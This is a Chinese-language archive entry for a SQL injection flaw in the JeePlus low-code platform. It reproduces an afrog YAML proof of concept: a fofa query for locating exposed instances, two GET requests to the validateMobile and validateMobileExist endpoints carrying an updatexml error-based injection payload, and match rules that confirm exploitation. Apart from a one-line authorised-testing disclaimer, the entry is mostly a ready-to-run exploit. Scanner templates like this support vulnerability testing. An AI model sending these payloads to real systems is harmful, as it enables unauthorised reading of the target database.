---
title: 'jeeplus-sys-user-validate-sqli: JeePlus低代码开发平台SQL注入'
cve: ''
severity: 高危
type: ''
vendor: jeeplus
product: JeePlus低代码开发平台
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/jeeplus-sys-user-validate-sqli.yaml
biupoc_url: https://poc.biu.life/ti/nFnecLVh4wJPe-xHlVQfmE0vSq2VE8pmFY7_7uC4M8UrsFy3-hoec41wUO01gdBp1K4uM3wo1M69CuqVgDEWYgCvjr_7qJgNup7LDWuxUadgzUZ7D5enFYbnXb-fwQ
references:
- https://github.com/adysec/POC/blob/main/wpoc/JeePlus%E4%BD%8E%E4%BB%A3%E7%A0%81%E5%BC%80%E5%8F%91%E5%B9%B3%E5%8F%B0/JeePlus%E4%BD%8E%E4%BB%A3%E7%A0%81%E5%BC%80%E5%8F%91%E5%B9%B3%E5%8F%B0%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://opc.csdn.net/696df573437a6b40336912d4.html
- https://cn-sec.com/archives/2517557.html
- https://cn-sec.com/archives/2511297.html
- https://cn-sec.com/archives/2475203.html
- https://www.cnblogs.com/pt007/p/11956111.html
- https://zhuanlan.zhihu.com/p/584148175
---

# jeeplus-sys-user-validate-sqli: JeePlus低代码开发平台SQL注入

> 数据来源：[BiuPoC](https://poc.biu.life/ti/nFnecLVh4wJPe-xHlVQfmE0vSq2VE8pmFY7_7uC4M8UrsFy3-hoec41wUO01gdBp1K4uM3wo1M69CuqVgDEWYgCvjr_7qJgNup7LDWuxUadgzUZ7D5enFYbnXb-fwQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：JeePlus低代码开发平台
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

JeePlus低代码开发平台SQL注入fofa: app="JeePlus"

## PoC

```yaml
id: jeeplus-sys-user-validate-sqli

info:
  name: JeePlus低代码开发平台SQL注入
  author: zan8in
  severity: high
  verified: true
  description: |-
    JeePlus低代码开发平台SQL注入
    fofa: app="JeePlus"
  reference:
    - https://github.com/zan8in/afrog-pocs/tree/main/pocs
  tags: jeeplus,sqli
  created: 2024/02/28

set:
  randInt: randomInt(1000000000, 9999999999)
rules:
  r0:
    request:
      method: GET
      path: /a/sys/user/validateMobile?&mobile=1%27+and+1%3D%28updatexml%281%2Cconcat%280x7e%2C%28select+md5%28{{randInt}}%29%29%2C0x7e%29%2C1%29%29+and+%271%27%3D%271
    expression: response.body.bcontains(b'XPATH syntax error:') && response.body.bcontains(bytes(substr(md5(string(randInt)),0,31)))
  r1:
    request:
      method: GET
      path: /a/sys/user/validateMobileExist?&mobile=1%27+and+1%3D%28updatexml%281%2Cconcat%280x7e%2C%28select+md5%28{{randInt}}%29%29%2C0x7e%29%2C1%29%29+and+%271%27%3D%271
    expression: response.body.bcontains(b'XPATH syntax error:') && response.body.bcontains(bytes(substr(md5(string(randInt)),0,31)))
expression: r0() || r1()
```

独立文件：[`pocs/2025/2025_jeeplus-sys-user-validate-sqli-jeeplus低代码开发平台sql注入.yaml`](../../pocs/2025/2025_jeeplus-sys-user-validate-sqli-jeeplus低代码开发平台sql注入.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/jeeplus-sys-user-validate-sqli.yaml
- https://github.com/adysec/POC/blob/main/wpoc/JeePlus%E4%BD%8E%E4%BB%A3%E7%A0%81%E5%BC%80%E5%8F%91%E5%B9%B3%E5%8F%B0/JeePlus%E4%BD%8E%E4%BB%A3%E7%A0%81%E5%BC%80%E5%8F%91%E5%B9%B3%E5%8F%B0%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://opc.csdn.net/696df573437a6b40336912d4.html
- https://cn-sec.com/archives/2517557.html
- https://cn-sec.com/archives/2511297.html
- https://cn-sec.com/archives/2475203.html
- https://www.cnblogs.com/pt007/p/11956111.html
- https://zhuanlan.zhihu.com/p/584148175
